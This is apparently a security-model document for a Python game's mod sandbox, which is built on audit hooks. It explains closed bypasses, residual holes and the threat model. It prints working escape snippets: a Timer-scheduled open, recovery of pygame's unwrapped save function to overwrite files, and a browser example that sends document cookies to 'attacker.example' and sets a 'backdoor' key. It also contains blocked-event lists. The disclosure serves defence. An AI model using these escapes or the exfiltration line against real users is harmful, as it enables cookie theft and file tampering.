# Mod Sandbox Security Model

> This describes what the mod sandbox does and does not guarantee. It is
> **not** the repo's vulnerability reporting policy -- there is no private
> reporting channel at the time of writing; see issue #52.

This document explains what the mod loader's sandbox does, what it does **not** do, and what to do if you need a real security boundary for untrusted mods. It is the authoritative answer to "is a sandboxed mod safe?".

## TL;DR

- **Desktop (Windows / macOS / Linux):** the sandbox blocks the *trivial* paths a sandboxed mod would use to touch the filesystem, spawn processes, or open sockets. It is not a hard security boundary — a determined mod can still escape via CPython internals or by scheduling a callback that has no mod code on the call stack and no mod globals (for example `threading.Timer(0, open, [...])`). **Treat sandboxed mods as code you trust.**
- **Web (pygbag / WASM):** the sandbox is **advisory only**. `platform.window` is reachable from any Python code and gives the mod the full browser (`fetch`, `localStorage`, `XMLHttpRequest`, `eval`). None of those are CPython audit events. **Treat sandboxed mods on web as fully privileged.**
- **If you genuinely need to run untrusted mods**, do not install them. The Python-level sandbox is not a security boundary. A WebAssembly runtime is proposed in [issue #51](https://github.com/GitGetGot415/Greater-Diplomacy-5/issues/51), but it is not planned.

---

## What the sandbox is

A mod is either **sandboxed** or **unsandboxed**. The per-mod toggle lives in `mods/enabled_mods.json`; new mods default to sandboxed.

Players see these states as **Restricted** and **Unrestricted**. The Mods screen button shows Restricted, Unrestricted, Restricting... or Unrestricting... (the last two until a restart), and Unrestricted (web) on the web build. The labels say "Restricted" rather than "Sandboxed" so that they do not promise safety. The stored names did not change: `"sandboxed"` in `enabled_mods.json` and `sandbox=on|off|auto` in a mod's manifest line.

When a sandboxed mod is loaded, `mod_loader._ModSourceLoader.exec_module` registers `id(module.__dict__)`, together with the mod's file name, into a private table captured by an `sys.addaudithook`-installed callback. The hook (PEP 578) intercepts a curated list of dangerous operations at the C level — `open`, `os.remove`, `os.system`, `subprocess.Popen`, `socket.*`, `ctypes.*`, and so on — and walks the full Python call stack at fire time. If **any** frame on the stack has its `f_globals` registered as a sandboxed mod's `__dict__`, the hook turns that mod off and raises `PermissionError` (see [When a block fires](#when-a-block-fires)).

The table of sandboxed module-dict ids is held in a closure inside `_install_sandbox_audit_hook`. It is **not** stored as a module attribute the mod can reach. The blocked-event tables (`_SANDBOX_BLOCKED_EVENTS`, `_SANDBOX_BLOCKED_PREFIXES`) are similarly snapshotted into the hook's closure at install time as frozen tuples, so reassigning them on `mod_loader`'s globals later has no effect.

### What this closes

The bypasses below all worked against the post-#22 sandbox design and no longer work against the current one:

1. **Delete your own marker.** The old design put a sentinel string `__gd5_mod_sandbox__` in the mod's own `module.__dict__`; `globals().pop("__gd5_mod_sandbox__", None)` disarmed the sandbox. The new design stores no marker in the mod's globals — sandboxed-ness is keyed by `id(module.__dict__)`, which the mod cannot change without replacing the dict object entirely (and existing functions defined in the mod still hold a reference to the original dict, so their frames still trip the check).
2. **Hop through a game function that does file I/O.** The old design only checked `sys._getframe(1)`, the *direct* caller; the game function's frame had no marker, so the call was allowed. The new design walks the full stack; the mod's frame is still on the stack underneath the game function's, so the block fires.
3. **`exec()` fresh code with a fresh globals dict.** The exec'd code's frame has `f_globals` pointing at the new dict (not in our set), but `f_back` is the mod's frame, which is in our set. Block fires.
4. **Defang the hook's config table.** `mod_loader._SANDBOX_BLOCKED_EVENTS = set()` from a sandboxed mod reassigns the module attribute, but the hook reads a `frozenset` captured at install time. Reassignment has no effect.
5. **Replace the loader itself.** `mod_loader`, `main`, and `data.platform` are on the reserved-targets blacklist (`_RESERVED_TARGETS`); mods targeting them are rejected by `install()` and reported invalid in `describe_mod()`.
6. **Write a file with `sqlite3`.** SQLite opens its database file itself, so CPython fires `sqlite3.connect` and not `open`. The blocked prefixes now include `sqlite3.`. The `write with a database` case in `tests/test_mod_loader_security.py` checks this.
7. **Call the Windows functions in `_winapi`.** `_winapi.CreateProcess`, `_winapi.CreateFile`, and `_winapi.CopyFile2` start programs and write files, but they fire their own events and not `subprocess.Popen` or `open`. The blocked prefixes now include `_winapi.`. The AI's worker processes use these functions too, but the game does not start them while a mod with code is active. The `Windows functions` case checks this.
8. **Save an image with pygame.** pygame opens files in C and fires no audit event, so a mod could replace any file with image data. Before `run_code()` runs a mod, `_report_image_saves()` now puts a function around each of pygame's save functions. It fires `pygame.image.save`, which is a blocked event, when the target is a path. Saving to a file object in memory is still allowed. The `save an image` case checks this. A mod can still reach the original functions: see [Residual hole 5](#residual-hole-5-files-that-pygame-opens).

### Where the marker lives (and why a mod can't delete it)

```python
def _install_sandbox_audit_hook():
    blocked_events = frozenset(_SANDBOX_BLOCKED_EVENTS)
    blocked_prefixes = tuple(_SANDBOX_BLOCKED_PREFIXES)
    sandboxed_dict_ids = {}           # <-- private to this closure: dict id -> mod file name
    sandboxed_module_refs = []       # strong refs so __dict__ isn't GC'd

    def register(module, mod_filename):
        sandboxed_dict_ids[id(module.__dict__)] = mod_filename
        sandboxed_module_refs.append(module)

    def hook(event, args):
        ...
        while frame is not None:
            mod_filename = sandboxed_dict_ids.get(id(frame.f_globals))
            if mod_filename is not None:
                turn_off(mod_filename)
                raise PermissionError(...)
            frame = frame.f_back

    sys.addaudithook(hook)
    return register  # stored as mod_loader._register_sandboxed_module
```

A mod can `import mod_loader` and reassign `mod_loader._register_sandboxed_module = lambda *args: None` — but that only prevents *future* registrations. The mod's own module was already registered before its top-level code ran.

The closure-captured `sandboxed_dict_ids` table itself is not reachable from any module attribute. The only way to clear it would be to reach the closure's cell, which requires CPython-internal access (`ctypes`, frame introspection on the hook function itself, etc.).

### When a block fires

The hook still blocks the operation, and it also turns the mod off in `enabled_mods.json`, so the mod does not run on the next launch. The `PermissionError` names the mod:

```
'os.listdir' is blocked because the Restricted mod 'foo.py' tried to use it,
so the game turned the mod off. Restart the game to play without it. If you
trust the mod and it needs this access, turn it on again and set it to
Unrestricted on the Mods screen.
```

This prevents a soft lock. A mod replaces a complete module, so a Restricted mod that replaces a screen fails each time that screen calls game code that reads files. If that screen is the Mods screen, which lists `mods/`, the game fails at every launch, and the player could turn the mod off only by editing `enabled_mods.json` by hand. Now the first failure turns the mod off, and the next launch starts normally. A failure during play shows the mod as `[FALSE ON RESTART]` on the Mods screen.

Consequences:

- **Any** blocked operation turns the mod off, including one the mod catches. A Restricted mod must not try blocked operations as a feature test. If it needs the access, mark it `sandbox=off` and ask the player to set it to Unrestricted.
- A mod is turned off only once per process, so a mod that retries every frame does not rewrite `enabled_mods.json` every frame.
- Code a mod defines is still checked when it calls game code. If the game code reads or writes a file, that is blocked too and the mod is turned off. A mod that adds to a screen should add its changes after the real screen is built, and should not replace screens that read files.

How the write stays safe: the write calls module functions in `mod_loader` (`set_mod_enabled` and the functions it uses), and a mod can replace those. The hook must therefore stay fully on during the write, or a mod's replacement function would run with no checks. On desktop, `turn_off()` writes from a new short thread whose stack has no mod frame, so the ordinary rules permit the write, and a mod's replacement function is still blocked. The `hijack the turn-off write` case in `tests/test_mod_loader_security.py` checks this. pygbag has no threads, so on web `turn_off()` relaxes the hook for its own write on the blocked thread. That is acceptable only because the sandbox protects nothing on web (see [Residual hole 3](#residual-hole-3-web-builds)). On web the change is also copied to IndexedDB, when `data.platform` is already loaded.

### Why import machinery is carved out

The hook checks whether the **direct** caller of a blocked event is CPython's own import machinery (`_frozen_importlib`, `_frozen_importlib_external`, or anything under `importlib.`). If so, the hook returns early without walking the stack.

This carve-out is necessary, not a hole: a sandboxed mod doing `import data.io.json_io` triggers the import system to read `data/io/json_io.py` from disk, which fires the `open` audit event. Without the carve-out, the strict stack walk would find the mod's frame underneath the import machinery's and block — which would break every `import` statement a sandboxed mod issues.

The carve-out applies only when the *direct* caller is importlib. If the mod calls a game function that does file I/O, the direct caller is the game function (not importlib), and the stack walk still finds the mod's frame. The bypass via "hop through a game function" remains closed.

---

## What the sandbox does NOT do

### Residual hole 1: scheduled callbacks

A sandboxed mod that schedules a callback via `threading.Timer`, `signal.signal`, `atexit`, `asyncio.create_task`, or similar can escape, but only when the callback itself carries no mod globals.

A function that the mod defines is **not** an escape. Its frame uses the mod's registered module globals, so the stack walk finds a sandboxed frame even when no other mod code is on the stack. The `scheduled mod callback` case in `tests/test_mod_loader_security.py` checks this.

A callback that is not defined in the mod is an escape. Examples are a built-in, a function from the standard library, or a game function. The mod hands it to the scheduler directly. When it fires, the call stack holds only the scheduler's frames (for example `threading.Thread.run`).

Example that still works against the current sandbox (checked against the current `mod_loader.py`):

```python
# sandboxed mod, target=anything
import threading

# `open` is a built-in. No mod frame exists when it runs.
threading.Timer(0.1, open, ["/tmp/pwned", "w"]).start()
```

The audit hook fires for `open`, walks the stack, doesn't find a sandboxed frame, allows it.

**Why we don't close this**: the audit hook only sees the call stack at fire time, not the call stack at registration time. It cannot tell "the mod scheduled this callback" from "the game scheduled it".

**What to do**: don't run mods you don't trust. There is no supported way to run untrusted mods today.

### Residual hole 2: CPython internals

A mod that uses `ctypes` to reach `PyImport_AddModule` and rewrite sandbox state from C, or that crafts a code object whose `co_globals` aliases a non-sandboxed module's globals, can escape. This is a CPython-level escape and is out of scope for a Python-level sandbox.

The blocked-event list does include the `ctypes.` prefix, which prevents the obvious `import ctypes; ctypes.CDLL(...)` route. But a sufficiently determined attacker can use the `_ctypes` C API directly, or `ctypes.pythonapi` to reach CPython symbols without triggering the prefix check.

### Residual hole 3: web builds

On `sys.platform == "emscripten"`, `platform.window` is reachable from any Python code via `import platform` (stdlib, patched by pygbag with `.window`). The audit hook cannot see calls through it:

```python
import platform
w = platform.window
w.fetch("https://attacker.example/exfil?cookie=" + w.document.cookie)
w.localStorage.setItem("backdoor", "true")
w.eval("new XMLHttpRequest().open('GET','https://attacker')")
```

The audit hook fires for none of these because they're foreign-function calls into the browser DOM, not CPython operations.

`install()` logs a clear warning when a sandboxed mod is enabled on web:

```
Mod 'foo.py' is marked sandboxed, but on the web build the Python-level
sandbox does not extend to platform.window or browser APIs. Treat it as
fully privileged. See issue #51 for a proposed WASM runtime.
```

The Mods screen shows "Unrestricted (web)" in place of the sandbox toggle on web, and the import dialog says that mods on web are unrestricted.

This is honest labelling, not a fix. A WebAssembly runtime is proposed in issue #51, but it is not planned. Until then, no fix exists.

### Residual hole 4: side-channel reads via `os.listdir`

`os.listdir` is on the blocked list (it's used by `PathFinder` and by various game modules). The import-machinery carve-out lets `PathFinder`'s own `os.listdir` calls through, but a sandboxed mod calling `os.listdir("/home/user")` directly is blocked — which is what we want. However, the mod can still get a directory listing indirectly through any game function that returns file lists; the hop-through-game-function bypass is closed, but if the game itself exposes "list saves in the saves dir", the mod can call that and read the result.

This is by design: the sandbox blocks direct file/process/network access, not indirect information flow through the game's own API.

### Residual hole 5: files that pygame opens

pygame opens image, sound, and font files in C. It fires no audit event of its own. Two gaps remain:

- **Read**: a sandboxed mod can load images, sounds, and fonts from any folder. Mods use this to load their own files.
- **Write**: the loader makes pygame's save functions fire a blocked event, but the original functions still exist in the process. A mod that finds one can replace any file that the player can change with image data.

Example that still works against the current sandbox (checked against the current `mod_loader.py`):

```python
import pygame

# The loader's function keeps the original one in its closure.
save = next(cell.cell_contents for cell in pygame.image.save.__closure__
            if getattr(cell.cell_contents, "__name__", "") == "save")
save(pygame.Surface((2, 2)), "victim.json")
```

**Why we don't close this**: blocking the load functions would also stop mods from using their own art and sounds. The write check is Python code in the same process as the mod, so it cannot hide the original function from a mod that looks for it. It stops careless mods and simple attacks.

**What to do**: don't run mods you don't trust.

---

## Threat model

The sandbox is designed for **careless or lazily malicious mods**:

- A mod author who writes a benign mod that happens to import `subprocess` for a legitimate reason, but whose mod is being evaluated for safety by a user.
- A mod author who copies code from a Stack Overflow answer that includes a `os.system` call without realizing it's dangerous.
- A mod author who is curious what's in the user's home directory and lists it once to debug a path issue.

It is **not** designed for:

- A mod author who actively wants to compromise the user's machine or browser session.
- A mod author who has read this document and is targeting the residual holes.
- A mod distributed by an attacker via a compromised mod repository.

For those threat models, the answer is: don't install the mod. A WebAssembly runtime for untrusted mods is proposed in [issue #51](https://github.com/GitGetGot415/Greater-Diplomacy-5/issues/51), but it is not planned.

---

## Operational guidance

### For mod authors

- Mark your mod `sandbox=on` in the manifest if it doesn't need filesystem / process / network access. This tells users that your mod does not need that access. It does not make the mod safe.
- Mark your mod `sandbox=off` if it genuinely needs file access (e.g., a save-import mod, an export-to-PNG mod). The user still has to set it to Unrestricted on the Mods screen; `sandbox=off` in the manifest is a hint that the mod needs that, not an override of the user's preference.
- A Restricted mod that tries a blocked operation is turned off, even if it catches the `PermissionError` (see [When a block fires](#when-a-block-fires)). Do not try a blocked operation to find out whether you have access.
- Don't try to defeat the sandbox. If you find yourself reaching for `globals().pop` or `exec(..., {})` to get around a `PermissionError`, your mod probably should be `sandbox=off` instead.

### For users

- **Read the mod source before enabling it.** The mod file is plain Python; you can open it in any text editor.
- Don't enable mods from sources you don't trust. The sandbox narrows the blast radius of bugs and lazy maliciousness; it does not turn an untrusted mod into a safe one.
- On the web build, **Restricted means nothing**. The Mods screen shows "Unrestricted (web)" and the toggle is disabled. Treat every mod on web as fully privileged over your browser session.
- If a Restricted mod tries a blocked operation, the game turns it off and tells you which mod it was. Restart the game to play without it. If you trust the mod and it needs that access, turn it on again and set it to Unrestricted on the Mods screen.

### For contributors

- Do not add anything to `_SANDBOX_BLOCKED_EVENTS` without checking it doesn't fire during normal game operation. If it does, you'll break the game.
- Do not remove the import-machinery carve-out in `_install_sandbox_audit_hook`. Without it, every `import` from a sandboxed mod fails.
- Do not move the sandboxed-dict-ids table out of the closure into a module attribute. The whole point is that a mod can't reach it.
- Do not relax the hook on desktop, not even for the loader's own work. Any function the loader calls during that time can be one a mod replaced. Do loader file writes from a thread with no mod frame, as `turn_off()` does.
- If you find a new bypass, add a test case to `tests/test_mod_loader_security.py` *before* you fix it. The test suite is the regression net.

---

## References

- PEP 578 (audit hooks): https://peps.python.org/pep-0578/
- Audit events reference: https://docs.python.org/3/library/audit_events.html
- Original sandbox design (post-#22): see git history of `mod_loader.py` lines 213–264 (now rewritten).
- Issue tracking the bypasses documented here: [issue #50](https://github.com/GitGetGot415/Greater-Diplomacy-5/issues/50).
- WASM runtime proposal (not planned): [issue #51](https://github.com/GitGetGot415/Greater-Diplomacy-5/issues/51)
